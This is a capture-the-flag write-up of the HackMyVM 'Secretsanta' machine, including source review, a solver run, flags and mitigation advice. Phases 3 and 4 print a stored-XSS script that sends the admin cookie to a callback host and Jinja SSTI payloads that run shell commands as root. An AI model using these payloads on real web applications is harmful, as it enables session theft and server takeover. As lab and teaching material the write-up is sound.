---
layout: page
title: "Secretsanta - HackMyVM Writeup"
subtitle: "Stored script steals a non-HttpOnly admin session from a simulated bot, then admin-dashboard Jinja SSTI executes as root"
permalink: /ctf/writeups/hackmyvm/secretsanta/
platform: hackmyvm
machine_name: "Secretsanta"
difficulty: Easy
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ '/assets/images/machines/secretsanta.png' | relative_url }}" alt="Secretsanta" class="hmv-avatar-glow" onerror="this.onerror=null;this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Secretsanta</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: only TCP/80"] --> B["Register user; create group; add participant"]
    B --> C["Participant name is inline script: callback + document.cookie"]
    C --> D["Root santabot reads /admin/dashboard every 60s"]
    D --> E["Bot GETs callback with the admin session cookie"]
    E --> F["Reuse cookie on /admin/dashboard; read user flag"]
    F --> G["Store Jinja SSTI participant; admin dashboard renders it"]
    G --> H["Root os.popen: id and base64 /root/root.txt"]
    H --> I["Delete test group and verify cleanup"]
```

> [!NOTE]
> Secretsanta is an Easy HackMyVM Linux machine by `eMVee`, released on
> 25 December 2026. It exposes a small Flask gift-exchange application on TCP/80.
> A root-owned bot simulates the administrator and renders every group's
> participant list, including attacker-controlled names, with Jinja
> `render_template_string`. A stored inline script steals the admin session
> first; the same admin view then gives root command execution through SSTI.

---

## Phase 1: Reconnaissance

### 1. Target and Services

The OVA was imported into VirtualBox 7.1.10 with 2048 MB RAM, one CPU, BIOS
firmware, and a host-only adapter on `192.168.56.0/24`. The default WSL
environment could not route to the host-only subnet, so full TCP discovery was
done from Windows with a pure-Python asyncio connect scanner.

```powershell
python tools\scan_tcp.py 192.168.56.129
```

```text
host=192.168.56.129 scanned=65535 open=[80] elapsed=39.1s
```

| Field | Value |
|-------|-------|
| IP address | `192.168.56.129` (DHCP) |
| MAC address | `08:00:27:A2:46:50` |
| Hostname | `SecretSanta` |
| OS | Debian GNU/Linux 13 (trixie) |
| Kernel | `6.12.111+deb13-amd64` |
| HTTP server | `Werkzeug/3.1.3 Python/3.13.5` |

Only TCP/80 is open. This was a TCP connect scan, not an Nmap service scan; UDP
was not tested. Timeouts in a connect scan are inconclusive, not proof of a
closed port.

### 2. Web Routes

The application is a Flask gift-exchange site with in-memory users and groups.
Unauthenticated requests to `/` redirect to `/login`. The login page displays a
hint:

> "Super Santa actively inspects all new users and groupnames reguralry. Questions
> can be send to santa@secretsanta.hmv."

| Route | Method | Purpose |
|-------|--------|---------|
| `/` | GET | User dashboard; admin redirects to `/admin/dashboard` |
| `/login` | GET, POST | Sign-in form |
| `/register` | POST | Creates a normal in-memory user |
| `/logout` | GET | Clears the session |
| `/create_group` | POST | Creates a group with an 8-hex-character id |
| `/add_participant/<gid>` | POST | Adds `p_name` and `p_email` to a group |
| `/delete_group/<gid>` | POST | Owner or admin deletes a group |
| `/admin/dashboard` | GET | Admin-only HQ Master Console |
| `/static/<path>` | GET | Static assets |

A normal account receives HTTP 403 on `/admin/dashboard`:

```text
Access Denied: Node restricted to high-tier administrative elfs.
```

Route fuzzing found no other endpoints. An apparent `/static/app.py` hit was an
OPTIONS false positive and returns 404 on GET.

---

## Phase 2: Application and Source Review

The VM disk was read-only cloned while powered off, and the application tree under
`/root/secretsanta` was reviewed. The application has two relevant processes:
`secretsanta.service` and `santabot.service`, both configured with `User=root`.

The Flask app stores users and groups in Python dictionaries (`USERS`, `GROUPS`)
that last only for the process lifetime. The built-in account
`santa@secretsanta.hmv` has role `admin`; registration always creates role `user`.
The Flask session cookie is signed and contains the user email. Its `HttpOnly`
flag is disabled explicitly:

```python
app.config['SESSION_COOKIE_HTTPONLY'] = False
```

There are two authorization issues in the normal account flow:

- `POST /add_participant/<group_id>` verifies only that a session exists and that
  the group exists. It never checks that the session user owns the group, so any
  authenticated user can add a participant to another user's group. This IDOR was
  manually confirmed cross-account during enumeration.
- The participant names and emails are accumulated into raw HTML and marked
  `safe` on the owner dashboard. That produces stored XSS for the group owner and
  for the admin bot, which views every group.

The public dashboard escapes group names, so Jinja syntax in a group or participant
field is not evaluated there. The admin dashboard is different. It builds a raw
row and passes it to `render_template_string`:

```python
raw_template_line = (
    f"<li>Pool: {group['name']} — Node: <strong>{p['name']}</strong> "
    f"({p['email']})</li>"
)
html_buffer += render_template_string(raw_template_line)
```

Because the web app runs as root, successful template injection becomes root
command execution. The admin template `templates/admin.html` also prints the user
flag in a `SYSTEM REWARD` banner.

### The Simulated Admin Bot

`admin_bot.py` is not a browser and has no DOM. Every 60 seconds it:

1. Logs in as the built-in admin with `requests.Session()` over
   `http://127.0.0.1:80/login`.
2. Requests `http://127.0.0.1:80/admin/dashboard`.
3. Extracts external `<script src="...">` URLs and inline `<script>` blocks.
4. For script code, extracts HTTP(S) URLs and checks for the keywords `cookie`,
   `data`, `exfil`, or `steal`.
5. Sends an HTTP GET to a matching URL with the URL-encoded admin `session` cookie
   appended as `data=` or `cookie=`.

That explains a dead end during earlier testing: `<img src=x onerror=...>` and
`<svg onload=...>` payloads are invisible to this parser. Only a `<script>` block
with a URL and an accepted keyword triggers the simulated exfiltration.

---

## Phase 3: Stored Script and Admin Session

After registering and logging in as a normal user, create a group and add a
participant whose name is an inline script:

{% raw %}
```html
<script>fetch('http://192.168.56.1:8000/?data='+document.cookie)</script>
```
{% endraw %}

The request is a normal form POST:

```text
POST /add_participant/<gid>
p_name=<script>fetch('http://192.168.56.1:8000/?data='+document.cookie)</script>
p_email=xss<tag>@secretsanta.hmv
```

The callback listener is a Python `ThreadingHTTPServer` on port 8000 bound to the
Windows host-only address `192.168.56.1`. The solver auto-detects that host
address with a UDP-connect lookup toward the target. It also verifies the payload
is reflected on the authenticated owner dashboard.

On its next cycle, the root bot reads `/admin/dashboard`. It matches the script's
URL and `cookie`/`data` keywords, then requests:

```http
GET /?data=session%3D<admin-cookie> HTTP/1.1
Host: 192.168.56.1:8000
```

The verified final callback was:

```text
2026-12-27 19:01:19  client=192.168.56.129  path=/  keys=[data]  captured=true
```

The captured admin `session` cookie was 78 characters long. Only its length is
logged; the cookie value is never saved in the summary or transcript. Loading that
cookie into a fresh session and requesting `/admin/dashboard` returns HTTP 200 with
the `HQ Master Console`.

---

## Phase 4: Admin-Dashboard SSTI to Root

The admin dashboard renders every participant row with
`render_template_string`. The solver stores this `id` payload as a second
participant:

{% raw %}
```jinja2
{{ 'ID_START' + cycler.__init__.__globals__.os.popen('id').read() + 'ID_END' }}
```
{% endraw %}

Requesting `/admin/dashboard` with the stolen admin session returns:

```text
uid=0(root) gid=0(root) groups=0(root)
```

The root flag is embedded in `/root/root.txt`, a 4,998-byte ASCII-art file that
is not safe to inject directly into HTML. The solver uses a base64 wrapper in the
same SSTI sink:

{% raw %}
```jinja2
{{ 'ROOTB64_START' + cycler.__init__.__globals__.os.popen('base64 -w0 /root/root.txt').read() + 'ROOTB64_END' }}
```
{% endraw %}

The delimited base64 blob is extracted from the admin dashboard response, decoded
locally, and checked against the raw SHA-256
`6578a773732c0c974df8203494272e3fe88e3757d5190e170aa00c023e4054c8`. The raw root
file is 4,998 bytes; the extracted flag token is 27 characters (28 bytes with the
trailing LF written to `root.flag`).

The user flag is read from the same admin-dashboard response before the SSTI
steps: a 47-character token, stored as 48 bytes with the trailing LF.

---

## Verified Solver and Cleanup

`tools/solve.py` automates the full chain from a clean boot:

1. Waits for the login page, registers a random normal user, logs in, creates a
   random group, and stores the callback script participant.
2. Starts the embedded callback listener and waits up to 150 seconds for the root
   bot.
3. Reuses the captured admin cookie on `/admin/dashboard` and captures the user
   flag.
4. Stores the `id` SSTI payload, confirms `uid=0(root)`, then stores the base64
   payload and decodes `/root/root.txt`.
5. Deletes the test group via `/delete_group/<gid>` as admin, re-fetches the admin
   dashboard, confirms the group name and test tag are gone, and logs out.

Verified final run:

```text
[*] target=http://192.168.56.129 callback=192.168.56.1:8000
[*] registered and logged in as Elf 784a0367
[*] created group e1cf17ef
[*] stored admin-bot XSS payload; waiting for Super Santa
[callback] {"ts": "2026-12-27 19:01:19", "client": "192.168.56.129", "path": "/", "keys": ["data"], "captured": true}
[*] captured admin session cookie (length=78)
[+] user flag captured (bytes=47, token=HMV...)
[+] SSTI command execution confirmed: uid=0(root) gid=0(root) groups=0(root)
[+] root flag captured (token_bytes=27, root_file_bytes=4998, raw_sha256=6578a773732c0c974df8203494272e3fe88e3757d5190e170aa00c023e4054c8)
[*] deleted group e1cf17ef; admin dashboard no longer contains test artifacts
[+] solve complete; flags and summary written
```

`loot/solver-run.json` records `cleanup_verified: true`. The solver does not write
files to the target. The test user remains in the process's in-memory `USERS`
dictionary until the service restarts; the VM was shut down cleanly after the final
run, which clears it. The supplied VM disk was not modified.

---

## Flags

| Stage | Flag | Evidence |
|-------|------|----------|
| User | `HMV{S4nt4_L3ft_H1s_Sess10n_Und3r_Th3_Xm4s_Tr33}` | Static `SYSTEM REWARD` banner in `admin.html`, read with the captured admin session |
| Root | `HMV{H0_H0_H0_M3rry_SST1m4s}` | `/root/root.txt`, read through the root Jinja SSTI payload and base64-decoded locally |

The normalized `user.flag` is 48 bytes including the trailing LF (SHA-256
`24a57167f4e8007a6d2870510fbf0e329f878fe0fd40a8e1d2a833e8c211883b`). The normalized
`root.flag` is 28 bytes including the trailing LF (SHA-256
`dbb79b1ef671eddc01c57a7bfab3e492271743786ece756cce88b349b9494328`). The raw
`/root/root.txt` is 4,998 bytes with SHA-256
`6578a773732c0c974df8203494272e3fe88e3757d5190e170aa00c023e4054c8`.

---

## Failed Leads and Validation Notes

- **Event-handler payloads:** `<img onerror>` and `<svg onload>` never triggered a
  callback. Source review showed the bot only parses `<script>` tags and extracts
  URLs by regex.
- **SSTI on the user dashboard:** Group and participant values are autoescaped on
  the normal dashboard (`safe` is used only for the prebuilt participant list).
  Jinja payloads are evaluated only on the admin dashboard.
- **Authentication bypass:** Login SQLi, case/whitespace email variants, missing
  fields, proxy/host header variants, and extra registration fields such as
  `role=admin` did not bypass authentication or elevate the account.
- **Session-secret cracking:** Common `rockyou.txt` candidates and a small custom
  list did not recover the Flask secret key; no secret file was recovered from the
  application directory.
- **Route fuzzing:** No additional routes were found. Static-path OPTIONS probes
  produced false positives; GET returned 404.
- **Second root route:** None was separately validated. The admin-dashboard SSTI is
  the documented root path; no exhaustive local privilege-escalation audit is
  claimed.

---

## Key Takeaways & Mitigation

1. **Never pass user input to `render_template_string`.** Use a fixed template and
   pass participant rows as autoescaped variables. A raw f-string plus
   `render_template_string` turns a participant name into server-side code.
2. **Do not render participant data with `safe`.** Build list rows with normal
   template escaping rather than concatenating raw HTML.
3. **Set `HttpOnly`, `Secure`, and `SameSite` on session cookies.** Here the admin
   cookie is explicitly readable by JavaScript, so any stored script steals the
   admin session.
4. **Treat an automated admin bot as a privileged user.** The bot renders
   attacker-controlled group data on every cycle. Run it with least privilege and
   never combine a script-parsing bot with a root web service.
5. **Do not run the web app or admin bot as root.** A dedicated service account
   would limit template injection to that account's privileges.
6. **Enforce object ownership on every group action.** `/add_participant/<gid>`
   must verify that the session user owns the group; the missing check is an IDOR
   even though the final chain does not need it.
7. **Keep flags out of shared templates.** A user-controlled admin view should not
   contain a reward banner that becomes readable after one cookie theft.
8. **Clean up test state.** Delete test groups and verify the admin dashboard no
   longer contains the group name or test tag after exploitation.

---

## Sources

- `sources/app.py` - sanitized Flask application with the admin SSTI sink
- `sources/admin_bot.py` - sanitized simulated bot showing script parsing and
  cookie exfiltration
- `sources/admin.html` - admin template containing the `SYSTEM REWARD` banner
- `sources/services/secretsanta.service` - root web service unit
- `sources/services/santabot.service` - root bot service unit
- `tools/solve.py` - reproducible end-to-end solver
- `loot/solver-run.json`, `loot/solver.log`, and `loot/root-id.txt` - verified run
  evidence and root identity
- `loot/root.txt`, `loot/user.flag`, and `loot/root.flag` - exact captured files

---

*Writeup by: vulnquest58 | Date: 27 December 2026 | Machine sequence: 410*
